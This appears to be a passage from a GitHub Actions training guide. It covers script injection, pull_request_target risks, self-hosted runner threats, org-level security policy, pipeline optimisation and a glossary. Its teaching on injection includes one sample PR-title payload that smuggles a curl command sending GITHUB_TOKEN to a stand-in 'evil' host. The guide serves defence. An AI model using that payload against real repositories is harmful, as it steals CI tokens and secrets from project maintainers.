**How script injection works:** Actions evaluates `${{ }}` expressions *before* the shell ever sees the `run:` block, splicing the literal result into the command string. `run: echo "PR title is ${{ github.event.pull_request.title }}"` with a PR titled `foo"; curl https://evil/exfil?token=$GITHUB_TOKEN; echo "` renders as a real shell command that executes the attacker's `curl` with your job's full token and secret access — this is not hypothetical; it's a documented real-world attack pattern against open-source projects. **The fix is indirection:** never interpolate `${{ }}` directly into `run:`; assign it to an `env:` variable and let the shell read that variable as data:
```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR title is $PR_TITLE"
```
Now semicolons, backticks, and `$(...)` in the title are inert string data, not code. Apply this discipline to *any* untrusted source: PR titles, issue bodies, branch names, commit messages — and note this reasoning also applies inside `uses:` actions' own `with:` inputs, if that action's internals pass a "command"/"script"/"args" input straight to a shell without sanitizing (audit the action's source at its pinned SHA if in doubt).

**The `pull_request_target` trap, in full:** it exists so workflows can perform privileged actions (posting a comment, updating a status) triggered by a fork PR — since plain `pull_request` from a fork gets a read-only token with no secrets and literally cannot do those things. But `pull_request_target` runs *your* workflow file with a write-scoped token and secrets **in the context of the base repo** — the danger word is "target." If that workflow also checks out and executes the fork's code (`ref: ${{ github.event.pull_request.head.sha }}` followed by `npm ci && npm test`), you've handed a stranger your write token, because their `package.json` scripts now run with full privilege. This attack class has a name in the security community: "pwn requests." **The safe pattern splits concerns into two workflows**: an unprivileged one triggered by `pull_request` does all code execution (read-only token, safe even for malicious forks), and a separate privileged one triggered by `workflow_run` (fires after the first completes) does *only* the privileged action, never checking out or running fork code — just reading the first workflow's conclusion.

**Self-hosted runners change the threat model entirely.** GitHub-hosted runners are ephemeral VMs — a compromised step's blast radius dies with that job's VM. Self-hosted runners are machines *you* operate, and unless configured otherwise they are **persistent**: a compromised step can plant a backdoor, cron job, or file that survives into future jobs — including jobs from other repos or teams if the runner is **shared**, enabling lateral movement. If the runner process itself has broad OS privileges, a compromise may escalate to the host, not just the workspace. This is especially dangerous for public repositories, where any contributor's fork PR could (depending on config) trigger a workflow on your own infrastructure. Mitigations: **ephemeral runners** (destroyed after exactly one job — via actions-runner-controller on Kubernetes, or cloud instance templates), **isolation** (containers/VMs on the runner host, never the bare host OS), **separate fleets** (never share a pool between public-repo/untrusted-PR jobs and private/sensitive-deploy jobs), and **least-privilege runner identity** (minimal OS permissions on the runner process itself).

**Org-level policy** complements per-workflow discipline: an **allowed-actions policy** (allow-all / local-actions-only / an explicit allowlist by owner/repo/SHA) enforced org-wide means a workflow trying to use an unapproved action fails at queue time, before any code runs — pairing an allowlist with SHA pinning is the strongest combined posture.

**Common pitfalls:** pinning the action itself but not auditing its *transitive* dependencies (an action's internals may call out to further mutable actions or download arbitrary binaries — read the source at the pinned SHA, be skeptical of dependency-heavy actions); using `env:` indirection correctly but then `echo`-ing that variable anyway (indirection prevents injection at template-evaluation time, it doesn't make logging the value safe); assuming `pull_request`'s read-only token is the *whole* security story (check your repo's fork-secret settings and any ambient credentials sitting in a self-hosted runner's environment); SHA-comment drift (fix: automate with Dependabot); fixing injection in `run:` but missing the same pattern inside a `uses:` action's `with:` inputs; `pull_request_target` "just for a label" scope-creeping over time as steps accrete (comment prominently why it's there and what it must never do; add a CI check scanning for the dangerous combination); over-trusting GitHub-hosted VM isolation as air-gapped (it's hardened, not literally air-gapped — for extremely sensitive workloads like release signing, consider dedicated ephemeral self-hosted runners with full isolation).

**Prove it:** Audit a workflow for three vulnerability classes — a tag-pinned third-party action (repin to a full SHA), an untrusted input interpolated directly into `run:` (refactor through `env:`), and an over-broad `permissions`/`pull_request_target` combination (fix all three) — and write up why a self-hosted runner would change your threat model.

---

## Level 10 — The Architect: Designing Fast, Observable Pipelines at Org Scale

**Capability:** Diagnose pipeline latency via critical path/redundant work; optimize via parallelization, granular caching, path-filtered/change-aware runs, test sharding; operate self-hosted/larger runner fleets with autoscaling and ephemerality; standardize via reusable-workflow libraries and required workflows; instrument observability; codify org security policy; know the platform's qualitative limits.

**Concepts in this cluster:** diagnosing pipeline latency (critical path, cold caches, redundant work) and optimizing it; self-hosted/larger runner fleets with autoscaling and ephemerality; org-wide standardization via reusable-workflow libraries and required workflows; observability (run analytics, flaky-test handling, cost attribution); codifying security policy across an org; knowing platform limits well enough to know when to verify current docs.

### Teaching

At org scale the question shifts from "does this work?" to "does this scale, cost the right amount, and stay secure as the org grows?" The central mental model, and the one fact everything else in this level serves: **a pipeline is a directed graph, and total wall-clock time equals the duration of its longest path (the critical path) — not the sum of every job's duration.** Speeding up a job that isn't on the critical path saves nothing. Every technique below is just a way to shorten or eliminate a node or edge on that path.

**Where time actually goes**, in four canonical buckets, each with its own remedy: **queue time** (runner unavailable — remedy: more runners or a larger tier); **cold setup** (no cache hit — remedy: a properly layered cache key, Level 5); **serial work that could be parallel** (a 25-minute test suite on one runner — remedy: sharding); **redundant work** (linting the whole repo when two files changed — remedy: path filtering, both trigger-level `paths:` from Level 2 and finer-grained in-workflow change detection like `dorny/paths-filter`, which lets a single workflow skip entire subsystems untouched by a given PR via `if: steps.changes.outputs.<name> == 'true'`).

**Sharding:** split a test suite across N parallel matrix cells, each running only its slice (`--shard=1/4` in Jest, `pytest-split`/`pytest-xdist`, `knapsack_pro` for RSpec). A 25-minute serial suite becomes roughly a 7-minute run across four shards. The matrix strategy (Level 5) is the delivery mechanism; the judgment call is shard count — too few leaves time on the table, too many means per-shard checkout/install/teardown overhead swamps the actual test time. Rule of thumb: optimal shard count ≈ `floor(test_duration / per-shard overhead)`.

**Self-hosted runners and autoscaling at scale:** GitHub-hosted runners start from a clean standardized image every time (great for correctness, mediocre if your setup itself takes minutes). Self-hosted options: **persistent** (fast startup, but accumulates state — avoid for anything security-sensitive), **ephemeral** (created per-job, destroyed after — equivalent safety to hosted, but needs an autoscaler like actions-runner-controller on Kubernetes or a cloud-native scaler), or GitHub's own **larger hosted runners** (more CPU/RAM, useful when the bottleneck is raw compute rather than setup cost). Ephemerality is non-negotiable for any self-hosted runner touching untrusted code (this is the Level 9 threat model, now applied as a scaling decision) — autoscaling policy typically scales up past a queue-depth threshold and scales down past an idle timeout.

**Org-wide standardization** extends Level 7's reusable workflows into policy: a dedicated repo (e.g. `myorg/ci-workflows`) holds shared `workflow_call`-triggered files (`_reusable-build.yml`, `_reusable-deploy.yml`, `_reusable-security-scan.yml`) that encode both the org's security posture (pinned SHAs, `permissions` blocks) and its performance optimizations (shared cache-key conventions, standard artifact names) — teams call them with `uses: myorg/ci-workflows/.github/workflows/_reusable-build.yml@main`, and the library team owns and versions them like a public API (major-version tags, not `@main`, for anything consumers depend on). **Required workflows** (an org-level GitHub setting) let a security team mandate that a specific workflow runs on every repo in the org, unconditionally — policy-as-code that no individual repo can opt out of.

**Security policy at org scale** builds directly on Levels 6 and 9: an **allowed-actions policy** org-wide (only GitHub-authored, or an explicit allowlist); the **default `GITHUB_TOKEN` permission** set org-wide to read-only, forcing every workflow to explicitly escalate rather than fail-open to write; and **fork PR controls** (write access / secrets for fork PRs) locked at the org level rather than left to individual repo settings. Verify current docs for the exact settings UI, since this evolves.

**Observability** is the instrument that tells you whether any of this worked. Three things to track: **duration** (GitHub's REST API exposes per-job/per-step timing for every run — export to a time-series store, chart p50/p95 per workflow, and trace regressions as step-function jumps back to the job that caused them); **flakiness** (a test failing non-deterministically poisons trust in every run it touches — track pass/fail by test name over time, and quarantine anything crossing a flake threshold rather than letting "just retry CI" become normalized, since that silently triples your real pipeline cost); **cost attribution** (GitHub bills by runner-minute, or infrastructure cost for self-hosted — tag runs by team/service/workflow-type so you can find the 20% of workflows consuming 80% of the minutes).

A **pipeline budget** — an explicit maximum acceptable CI duration, alerted on when breached — is the forcing function that keeps all of the above from being a one-time exercise; without one, pipelines drift upward indefinitely as features accrete, and nobody notices a 10-minute pipeline has become 35 minutes until someone finally complains.

**Common pitfalls:** optimizing a job that isn't on the critical path (always draw the critical path first — every optimization effort should target it); a cache key so specific (e.g. including `github.sha`) that hit rate is effectively zero; sharding past the benefit point (overhead-per-shard exceeds the time saved); a reusable-workflow library that breaks all consumers simultaneously because it wasn't versioned with tags; persistent self-hosted runners accumulating cross-job state (require ephemerality for anything touching untrusted code, and prefer it everywhere for operational simplicity); flaky tests treated as ambient noise rather than quarantined and tracked; a required workflow set up once and never revisited (a security scan checking a two-year-stale CVE database is worse than no scan, because it creates false confidence); no explicit pipeline budget, so duration drifts upward unnoticed; measuring total runner-minutes without attribution, making cost-cutting unfocused; assuming a shared self-hosted fleet is fine for fork PRs "because it's faster" (fork PR jobs must never run on runners with access to org secrets or internal network resources — a hard rule, not a guideline).

**Prove it:** Take a slow, sprawling pipeline and produce an architect's plan — measure the critical path, cut it via parallelization/sharding/caching/path-filters, standardize shared logic into an org reusable-workflow library with enforced least-privilege defaults, define how you'd monitor duration/flakiness/cost — then implement the highest-leverage cuts and show before/after run times.

---

## Glossary

**action** — The smallest reusable unit in Actions, callable from a `uses:` step. Three kinds: JavaScript, Docker container, composite.

**action.yml** — The manifest every action needs at its repo root: name, description, inputs, outputs, and the `runs` entrypoint.

**approval gate** — A deployment environment's required-reviewer pause; the job cannot proceed until approved in the UI.

**artifact** — A file/directory a job uploads to persist beyond the job's lifetime, for cross-job or human retrieval, with a configurable retention period.

**branch filter** — `branches:`/`branches-ignore:` under an event, restricting which branches trigger it. Glob-capable.

**cache / cache key / cache hit / cache miss** — `actions/cache` saves/restores a directory keyed by a string (typically a lockfile hash). A hit means an exact key match (nothing re-saved); a miss falls through to `restore-keys` or restores nothing (and saves fresh at run end).

**composite action** — An action using `runs.using: composite`, executing its steps inline in the caller's job/runner — no new execution context.

**concurrency group** — A named mutex (`concurrency: group:`) that cancels (`cancel-in-progress: true`) or queues competing runs.

**context** — A structured runtime object in expressions: `github`, `env`, `secrets`, `steps`, `jobs`, `runner`, `inputs`, `needs`.

**continue-on-error** — A step/job flag marking a failure as a non-fatal warning so downstream work still proceeds.

**critical path** — The longest chain of sequentially dependent jobs; total wall-clock time cannot be shorter than this chain regardless of parallelism elsewhere.

**default environment variables** — Read-only vars GitHub injects automatically: `GITHUB_SHA`, `GITHUB_REF`, `GITHUB_REPOSITORY`, `GITHUB_WORKSPACE`, `GITHUB_RUN_ID`, `RUNNER_OS`, etc.

**deployment environment** — A named target (`staging`, `production`) in repo settings; jobs targeting it can be gated by protection rules and gain access to its scoped secrets.

**download-artifact / upload-artifact** — The retrieval/storage actions for a named artifact within one workflow run.

**environment secret** — A secret scoped to a specific environment, accessible only to jobs declaring `environment: <name>`.

**ephemeral runner** — A self-hosted runner that handles exactly one job and is then discarded, eliminating state bleed between jobs.

**event / event payload** — The occurrence (`push`, `pull_request`, `schedule`, `workflow_dispatch`, `repository_dispatch`, etc.) that fires a workflow, and the JSON object describing it in full.

**expression** — A fragment of Actions' expression language inside `${{ }}`, accessing contexts and functions (`contains()`, `startsWith()`, `toJSON()`, `fromJSON()`).

**fail-fast** — A matrix flag (default `true`) that cancels remaining matrix jobs the moment one fails.

**filter pattern** — A glob string in branch/tag/path filters.

**GITHUB_ENV** — A file path env var; a step appends `KEY=VALUE` to inject env vars into all subsequent steps of the same job.

**GITHUB_OUTPUT** — A file path env var; a step writes `key=value` to expose named step outputs to later steps in the same job.

**GITHUB_TOKEN** — The auto-minted, short-lived token authenticating as `github-actions[bot]`, scoped per-repo, expiring at job end.

**github context** — Exposes `github.sha`, `github.ref`, `github.event_name`, `github.actor`, `github.repository`, `github.event`, etc.

**GitHub-hosted runner** — A GitHub-provisioned, ephemeral VM (`ubuntu-latest`/`windows-latest`/`macos-latest`), discarded after each job.

**id-token** — The OIDC permission (`id-token: write`) allowing a job to request a short-lived JWT that cloud providers can trust for keyless credential exchange.

**if conditional** — A step/job property gating execution on a boolean expression; status functions (`success()`, `failure()`, `always()`, `cancelled()`) control behavior relative to upstream outcome.

**include/exclude** — Matrix sub-keys adding one-off combinations or removing specific cells from the generated grid.

**job / job DAG / job output** — A named unit of steps on its own runner; the dependency graph formed by `needs:`; a value a job exposes to downstream jobs via `outputs:`, sourced from a step output.

**least privilege** — Granting only the permissions a job actually needs, via the `permissions:` block.

**marketplace action** — A published action discoverable on the GitHub Marketplace; trust must be evaluated (see SHA pinning).

**matrix strategy** — `strategy.matrix` generating one job instance per combination of declared variable values.

**needs** — The job-level key naming direct dependency jobs, forming ordering plus context access to their outputs/results.

**OIDC (OpenID Connect)** — The protocol letting a workflow authenticate to a cloud provider via a signed, short-lived JWT instead of a stored credential.

**path filter** — `paths:`/`paths-ignore:` restricting a run to events touching matching file paths.

**permissions** — The workflow/job-level block scoping `GITHUB_TOKEN`'s capabilities; specifying any scope defaults all others to `none`.

**protection rule** — A constraint on a deployment environment (required reviewers, wait timers, branch restrictions) gating jobs that target it.

**pull_request / pull_request_target** — The safe fork-PR trigger (read-only token, no secrets) vs. the base-repo-context trigger (write token, secrets) — dangerous if combined with checking out fork code.

**push event** — Fires on commits to a matching branch/tag; the most common CI trigger.

**required reviewer** — A person/team on an environment's protection rules who must approve before a targeting job proceeds.

**restore-keys** — A fallback prefix-match list for `actions/cache` when the primary key misses.

**reusable workflow** — A `.yml` file exposing `on: workflow_call`, invoked via `uses:` at the job level, running as its own separate job(s).

**runner / runs-on** — The machine executing a job's steps; the job-level key selecting which runner label/image to use.

**schedule (cron)** — A `cron:`-syntax trigger evaluated in UTC against the default branch, subject to best-effort delay and inactivity auto-disable.

**secret / secret masking** — An encrypted value injected as an env var, masked (`***`) in logs as a last-resort safety net; not available to fork-triggered PRs by default.

**self-hosted runner** — A machine you register and manage yourself; carries persistent-state and untrusted-code risk unless made ephemeral and isolated.

**setup action** — `actions/setup-*` family installing and pinning a specific language runtime/tool version onto `PATH`.

**SHA pinning** — Referencing an action at a full immutable commit SHA rather than a mutable tag or branch.

**sharding** — Splitting a test suite across parallel jobs by index/total-count to cut wall-clock time roughly proportionally.

**step / step output / steps context** — A single `run`/`uses` task in a job; a named value a step publishes via `GITHUB_OUTPUT`; the expression-accessible object holding steps' outputs/results in the current job.

**supply-chain security** — Protecting the integrity of third-party code entering the pipeline: SHA pinning, permission review, Dependabot, preferring well-audited actions.

**trigger** — The `on:` configuration specifying which events (with filters) cause a workflow to run.

**wait timer** — A mandatory delay on a protected environment before a waiting deployment job may proceed, even after approval.

**workflow / workflow_call / workflow_dispatch** — The top-level `.yml` automation unit; the trigger making a workflow callable by other workflows; the manual on-demand trigger with typed inputs.

---

*As the source material repeatedly notes: specific numeric limits (cache size caps, artifact retention days, concurrency limits, nesting depth, minutes/pricing) change with GitHub's platform updates. Treat any numbers mentioned above as illustrative and verify against current GitHub Actions documentation before relying on them.*
